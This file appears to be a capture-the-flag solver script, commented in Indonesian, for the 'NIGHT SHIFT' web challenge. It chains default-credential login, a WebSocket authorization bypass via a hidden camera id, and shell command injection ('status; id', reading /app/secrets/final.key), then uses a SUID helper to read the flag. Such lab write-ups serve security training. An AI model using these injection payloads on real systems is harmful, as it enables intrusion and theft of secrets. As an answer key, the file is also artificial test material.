#!/usr/bin/env python3
"""
Solver - NIGHT SHIFT: Building Operations System
CTF Hacktoday - Web Exploitation

Rantai exploit-nya:
1. Login pakai kredensial default          -> dapet session cookie (nsid)
2. Buka koneksi WebSocket /ws bawa cookie itu
3. Subscribe ke camera id 99 (id "internal", gak pernah muncul di
   /api/cameras yang cuma nampilin id 1-6) -> server nembak balik
   maintenance.console buat node MT-99 tanpa ngecek otorisasi
4. Kirim maintenance.command dengan payload command injection
   (field "command" digabung mentah-mentah ke shell di backend)
   -> RCE sebagai user "appuser" (non-root)
5. appuser gak bisa cat /app/secrets/final.key langsung (permission denied,
   filenya 600 root:root)
6. Jalanin /usr/local/bin/nightshift-unlock --unlock (binary SUID root)
   buat baca flag-nya

Pakai:
    pip install -r requirements.txt
    python3 solve.py --host localhost --port 8080
"""

import argparse
import json
import re
import sys

import requests
import websocket  # dari package websocket-client

DEFAULT_USERNAME = "operator"
DEFAULT_PASSWORD = "N1ghtShift#2026"

FLAG_RE = re.compile(r"HackToday26\{[^}]+\}")


def log(msg):
    print(f"[*] {msg}")


def login(base_url, username, password):
    session = requests.Session()
    resp = session.post(
        f"{base_url}/api/login",
        json={"username": username, "password": password},
        timeout=10,
    )
    if resp.status_code != 200:
        log(f"Login gagal ({resp.status_code}): {resp.text}")
        sys.exit(1)

    cookie = session.cookies.get("nsid")
    if not cookie:
        log("Login sukses tapi cookie 'nsid' gak ketemu, cek server-nya.")
        sys.exit(1)

    log(f"Login berhasil, session cookie: {cookie[:12]}...")
    return cookie


def ws_send_recv(ws, payload):
    ws.send(json.dumps(payload))
    raw = ws.recv()
    return json.loads(raw)


def solve(host, port, use_tls=False, verbose=True):
    scheme = "https" if use_tls else "http"
    ws_scheme = "wss" if use_tls else "ws"
    base_url = f"{scheme}://{host}:{port}"
    ws_url = f"{ws_scheme}://{host}:{port}/ws"

    # 1) Login lewat REST API biasa
    cookie = login(base_url, DEFAULT_USERNAME, DEFAULT_PASSWORD)

    # 2) Konek WebSocket, bawa cookie session dari login tadi
    ws = websocket.create_connection(ws_url, header=[f"Cookie: nsid={cookie}"])
    log("WebSocket /ws konek.")

    # 3) Subscribe ke camera 99 -> ini yang harusnya gak boleh diakses
    #    dari sisi HTTP normal, tapi WS-nya gak ngecek otorisasi buat
    #    id >= 90.
    resp = ws_send_recv(ws, {"type": "camera.subscribe", "camera": 99})
    if verbose:
        log(f"Response subscribe camera 99: {resp}")

    if resp.get("type") != "maintenance.console":
        log("Gak dapet maintenance.console, kemungkinan target udah dipatch.")
        ws.close()
        sys.exit(1)

    node = resp["node"]
    log(f"Auth bypass berhasil, dapet akses ke node: {node}")

    # 4) Test command injection pake payload ringan dulu
    resp = ws_send_recv(
        ws, {"type": "maintenance.command", "node": node, "command": "status; id"}
    )
    if verbose:
        log("Output 'status; id':")
        print(resp.get("output", ""))

    # 5) Buktiin flag emang gak bisa dibaca langsung (opsional, cuma buat demo)
    resp = ws_send_recv(
        ws,
        {
            "type": "maintenance.command",
            "node": node,
            "command": "status; cat /app/secrets/final.key",
        },
    )
    if verbose:
        log("Coba cat langsung /app/secrets/final.key (harusnya permission denied):")
        print(resp.get("output", ""))

    # 6) Pakai SUID helper buat baca flag beneran
    resp = ws_send_recv(
        ws,
        {
            "type": "maintenance.command",
            "node": node,
            "command": "status; /usr/local/bin/nightshift-unlock --unlock",
        },
    )
    output = resp.get("output", "")
    if verbose:
        log("Output nightshift-unlock --unlock:")
        print(output)

    ws.close()

    match = FLAG_RE.search(output)
    if match:
        print(f"\n[+] FLAG: {match.group(0)}")
    else:
        log("Flag gak ketemu di output, cek manual pola regex-nya atau state target.")
        sys.exit(1)


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Solver NIGHT SHIFT CTF")
    parser.add_argument("--host", default="localhost", help="host target")
    parser.add_argument("--port", default=8080, type=int, help="port target")
    parser.add_argument("--tls", action="store_true", help="pakai https/wss")
    parser.add_argument("-q", "--quiet", action="store_true", help="kurangin log")
    args = parser.parse_args()

    solve(args.host, args.port, use_tls=args.tls, verbose=not args.quiet)
